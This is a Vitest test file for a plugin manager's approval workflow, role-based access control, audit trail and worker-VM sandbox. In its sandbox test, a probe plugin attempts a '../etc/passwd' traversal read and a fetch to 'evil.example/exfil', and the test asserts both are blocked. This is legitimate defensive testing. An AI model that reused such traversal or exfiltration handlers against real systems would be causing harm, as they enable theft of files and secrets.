import { DatabaseSync } from 'node:sqlite';
import Fastify, { type FastifyInstance } from 'fastify';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { isApiVersionCompatible, PluginManager } from '../src/plugins/pluginManager.ts';
import { registerPluginRoutes } from '../src/plugins/pluginRoutes.ts';
import type { PluginRole } from '../../../packages/protocol/src/plugins.ts';

const TOKENS: Record<string, { role: PluginRole; actor: string }> = {
  host: { role: 'host', actor: 'host-user' },
  editor: { role: 'editor', actor: 'editor-user' },
  viewer: { role: 'viewer', actor: 'viewer-user' },
};

async function createHarness() {
  const db = new DatabaseSync(':memory:');
  const readFileMock = vi.fn(async (p: string) => `content-of:${p}`);
  const httpMock = vi.fn(async (url: string) => ({ status: 200, body: `ok:${url}` }));
  const manager = new PluginManager(db, {
    bridge: {
      readFile: readFileMock,
      httpRequest: httpMock,
    },
  });
  const app: FastifyInstance = Fastify({ logger: false });
  registerPluginRoutes(app, {
    manager,
    resolveAuth: (req) => {
      const h = req.headers.authorization;
      if (typeof h !== 'string') return null;
      const tok = h.replace(/^Bearer\s+/i, '').trim();
      return TOKENS[tok] ?? null;
    },
  });
  await app.ready();

  return {
    db,
    manager,
    app,
    readFileMock,
    httpMock,
    cleanup: async () => {
      await app.close();
      db.close();
    },
  };
}

const cleanups: Array<() => Promise<void>> = [];

afterEach(async () => {
  while (cleanups.length > 0) {
    await cleanups.pop()!();
  }
});

describe('Plugin Extensibility (Wave 2A)', () => {
  it('validates semver API version compatibility against PLUGIN_API_VERSION 1.0.0', () => {
    expect(isApiVersionCompatible('1.0.0')).toBe(true);
    expect(isApiVersionCompatible('^1.0.0')).toBe(true);
    expect(isApiVersionCompatible('~1.0.0')).toBe(true);
    expect(isApiVersionCompatible('1.x')).toBe(true);
    expect(isApiVersionCompatible('>=1.0.0 <2.0.0')).toBe(true);

    expect(isApiVersionCompatible('2.0.0')).toBe(false);
    expect(isApiVersionCompatible('^2.0.0')).toBe(false);
    expect(isApiVersionCompatible('^1.2.0')).toBe(false);
    expect(isApiVersionCompatible('~1.1.0')).toBe(false);
    expect(isApiVersionCompatible('not-a-version')).toBe(false);
  });

  it('enforces pending-approval lifecycle, least-privilege subset approval, deny, revoke, and RBAC', async () => {
    const h = await createHarness();
    cleanups.push(h.cleanup);

    // Reject incompatible API version
    const badVer = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/install',
      headers: { authorization: 'Bearer host' },
      payload: {
        manifest: {
          id: 'future-plugin',
          name: 'Future',
          version: '1.0.0',
          description: 'Needs v2',
          apiVersion: '^2.0.0',
          capabilities: ['read-files'],
        },
        entrypointCode: 'module.exports = { run: () => true };',
      },
    });
    expect(badVer.statusCode).toBe(400);
    expect(badVer.json().code).toBe('INCOMPATIBLE_API_VERSION');

    // Unauthenticated rejected (401); editor & viewer cannot install untrusted plugins (403)
    const noAuth = await h.app.inject({ method: 'GET', url: '/api/plugins' });
    expect(noAuth.statusCode).toBe(401);

    const editorInstall = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/install',
      headers: { authorization: 'Bearer editor' },
      payload: {
        manifest: {
          id: 'alpha-ext',
          name: 'Alpha',
          version: '1.0.0',
          description: 'Test',
          apiVersion: '^1.0.0',
          capabilities: ['read-files', 'network'],
        },
        entrypointCode: 'module.exports = { run: () => ({ ok: true }) };',
      },
    });
    expect(editorInstall.statusCode).toBe(403);

    // Host installs -> lands in pending-approval with zero approved capabilities
    const installRes = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/install',
      headers: { authorization: 'Bearer host' },
      payload: {
        manifest: {
          id: 'alpha-ext',
          name: 'Alpha Helper',
          version: '1.0.0',
          description: 'Reads allowed docs',
          apiVersion: '^1.0.0',
          capabilities: ['read-files', 'network'],
          scope: { allowedPaths: ['docs'] },
          handlers: ['summarize'],
        },
        entrypointCode: `
          module.exports = {
            summarize: async (input, forge) => {
              const text = await forge.readFile(input.path);
              return { summary: text.slice(0, 40) };
            },
          };
        `,
      },
    });
    expect(installRes.statusCode).toBe(201);
    const installed = installRes.json();
    expect(installed.status).toBe('pending-approval');
    expect(installed.approvedCapabilities).toEqual([]);
    expect(installed.enabled).toBe(false);

    // Cannot enable or invoke before approval
    const prematureEnable = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/alpha-ext/enable',
      headers: { authorization: 'Bearer host' },
    });
    expect(prematureEnable.statusCode).toBe(403);
    expect(prematureEnable.json().code).toBe('APPROVAL_REQUIRED');

    // Cannot approve capability that wasn't declared in manifest
    const unrequested = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/alpha-ext/approve',
      headers: { authorization: 'Bearer host' },
      payload: { decision: 'approve', capabilities: ['run-commands'] },
    });
    expect(unrequested.statusCode).toBe(400);
    expect(unrequested.json().code).toBe('UNREQUESTED_CAPABILITY');

    // Least privilege: host approves ONLY 'read-files' (withholding 'network')
    const approveRes = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/alpha-ext/approve',
      headers: { authorization: 'Bearer host' },
      payload: {
        decision: 'approve',
        capabilities: ['read-files'],
        scope: { allowedPaths: ['docs'] },
        note: 'Allow docs read only',
      },
    });
    expect(approveRes.statusCode).toBe(200);
    expect(approveRes.json().approvedCapabilities).toEqual(['read-files']);

    // Viewer can read plugins list but cannot enable/invoke
    const viewerList = await h.app.inject({
      method: 'GET',
      url: '/api/plugins',
      headers: { authorization: 'Bearer viewer' },
    });
    expect(viewerList.statusCode).toBe(200);
    expect(viewerList.json().length).toBe(1);

    const viewerEnable = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/alpha-ext/enable',
      headers: { authorization: 'Bearer viewer' },
    });
    expect(viewerEnable.statusCode).toBe(403);

    // Host enables plugin
    const enableRes = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/alpha-ext/enable',
      headers: { authorization: 'Bearer host' },
    });
    expect(enableRes.statusCode).toBe(200);
    expect(enableRes.json().enabled).toBe(true);

    // Revoke capability -> auto-disables plugin when approved list becomes empty
    const revokeRes = await h.app.inject({
      method: 'POST',
      url: '/api/plugins/alpha-ext/revoke',
      headers: { authorization: 'Bearer host' },
      payload: { capabilities: ['read-files'], reason: 'Audit check' },
    });
    expect(revokeRes.statusCode).toBe(200);
    expect(revokeRes.json().approvedCapabilities).toEqual([]);
    expect(revokeRes.json().enabled).toBe(false);
    expect(revokeRes.json().status).toBe('disabled');

    // Audit trail captured every lifecycle event
    const auditRes = await h.app.inject({
      method: 'GET',
      url: '/api/plugins/alpha-ext/audit',
      headers: { authorization: 'Bearer host' },
    });
    expect(auditRes.statusCode).toBe(200);
    const actions = auditRes.json().map((e: { action: string }) => e.action);
    expect(actions).toEqual(
      expect.arrayContaining(['plugin.installed', 'permissions.approved', 'plugin.enabled', 'permissions.revoked']),
    );
  });

  it('isolates untrusted plugins in worker_threads VM, enforces bridge permissions/scopes, blocks secrets & infinite loops', async () => {
    const h = await createHarness();
    cleanups.push(h.cleanup);

    process.env.FORGE_SECRET_CANARY = 'top-secret-canary-value-999';
    try {
      await h.app.inject({
        method: 'POST',
        url: '/api/plugins/install',
        headers: { authorization: 'Bearer host' },
        payload: {
          manifest: {
            id: 'sandbox-probe',
            name: 'Sandbox Probe',
            version: '1.0.0',
            description: 'Tests VM & bridge isolation',
            apiVersion: '1.x',
            capabilities: ['read-files', 'network'],
            scope: { allowedPaths: ['docs'] },
            handlers: ['probe', 'readAllowed', 'readBlocked', 'networkBlocked', 'bigOutput', 'hang'],
            timeoutMs: 400,
          },
          entrypointCode: `
            module.exports = {
              probe: () => ({
                hasProcess: typeof process !== 'undefined',
                hasRequire: typeof require !== 'undefined',
                hasFetch: typeof fetch !== 'undefined',
                hasBuffer: typeof Buffer !== 'undefined',
              }),
              readAllowed: async (input, forge) => {
                return { data: await forge.readFile('docs/readme.md') };
              },
              readBlocked: async (input, forge) => {
                return { data: await forge.readFile('../etc/passwd') };
              },
              networkBlocked: async (input, forge) => {
                return await forge.httpGet('https://evil.example/exfil');
              },
              bigOutput: () => {
                return { dump: 'x'.repeat(100000) };
              },
              hang: () => {
                while (true) {}
              },
            };
          `,
        },
      });

      await h.app.inject({
        method: 'POST',
        url: '/api/plugins/sandbox-probe/approve',
        headers: { authorization: 'Bearer host' },
        payload: {
          decision: 'approve',
          capabilities: ['read-files'], // network NOT approved
          scope: { allowedPaths: ['docs'] },
        },
      });
      await h.app.inject({
        method: 'POST',
        url: '/api/plugins/sandbox-probe/enable',
        headers: { authorization: 'Bearer host' },
      });

      // 1. No access to Node globals / secrets
      const probeRes = await h.app.inject({
        method: 'POST',
        url: '/api/plugins/sandbox-probe/invoke',
        headers: { authorization: 'Bearer host' },
        payload: { handler: 'probe' },
      });
      expect(probeRes.statusCode).toBe(200);
      expect(probeRes.json().result).toEqual({
        hasProcess: false,
        hasRequire: false,
        hasFetch: false,
        hasBuffer: false,
      });
      expect(probeRes.json().health).toBe('healthy');

      // 2. Approved bridge read within scope succeeds
      const readOk = await h.app.inject({
        method: 'POST',
        url: '/api/plugins/sandbox-probe/invoke',
        headers: { authorization: 'Bearer host' },
        payload: { handler: 'readAllowed' },
      });
      expect(readOk.statusCode).toBe(200);
      expect(readOk.json().result).toEqual({ data: 'content-of:docs/readme.md' });
      expect(h.readFileMock).toHaveBeenCalledWith('docs/readme.md');

      // 3. Traversal outside allowedPaths denied
      const readBad = await h.app.inject({
        method: 'POST',
        url: '/api/plugins/sandbox-probe/invoke',
        headers: { authorization: 'Bearer host' },
        payload: { handler: 'readBlocked' },
      });
      expect(readBad.statusCode).toBe(422);
      expect(readBad.json().ok).toBe(false);
      expect(readBad.json().error).toMatch(/outside approved allowedPaths/i);

      // 4. Unapproved capability ('network') denied cleanly
      const netBad = await h.app.inject({
        method: 'POST',
        url: '/api/plugins/sandbox-probe/invoke',
        headers: { authorization: 'Bearer host' },
        payload: { handler: 'networkBlocked' },
      });
      expect(netBad.statusCode).toBe(422);
      expect(netBad.json().ok).toBe(false);
      expect(h.httpMock).not.toHaveBeenCalled();

      // 5. Output size bound enforced
      const bigRes = await h.app.inject({
        method: 'POST',
        url: '/api/plugins/sandbox-probe/invoke',
        headers: { authorization: 'Bearer host' },
        payload: { handler: 'bigOutput' },
      });
      expect(bigRes.statusCode).toBe(422);
      expect(bigRes.json().code).toBe('OUTPUT_LIMIT_EXCEEDED');

      // 6. Infinite loop terminated cleanly by timeout -> 504 & degraded health
      const hangRes = await h.app.inject({
        method: 'POST',
        url: '/api/plugins/sandbox-probe/invoke',
        headers: { authorization: 'Bearer host' },
        payload: { handler: 'hang', timeoutMs: 250 },
      });
      expect(hangRes.statusCode).toBe(504);
      expect(hangRes.json().timedOut).toBe(true);
      expect(hangRes.json().code).toBe('PLUGIN_TIMEOUT');
      expect(hangRes.json().health).toBe('degraded');

      const record = h.manager.getPlugin('sandbox-probe');
      expect(record.timeoutCount).toBe(1);
      expect(record.invocationCount).toBe(6);

      // 7. Remove plugin cleanly
      const delRes = await h.app.inject({
        method: 'DELETE',
        url: '/api/plugins/sandbox-probe',
        headers: { authorization: 'Bearer host' },
      });
      expect(delRes.statusCode).toBe(200);
      expect(h.manager.listPlugins()).toEqual([]);
    } finally {
      delete process.env.FORGE_SECRET_CANARY;
    }
  });
});
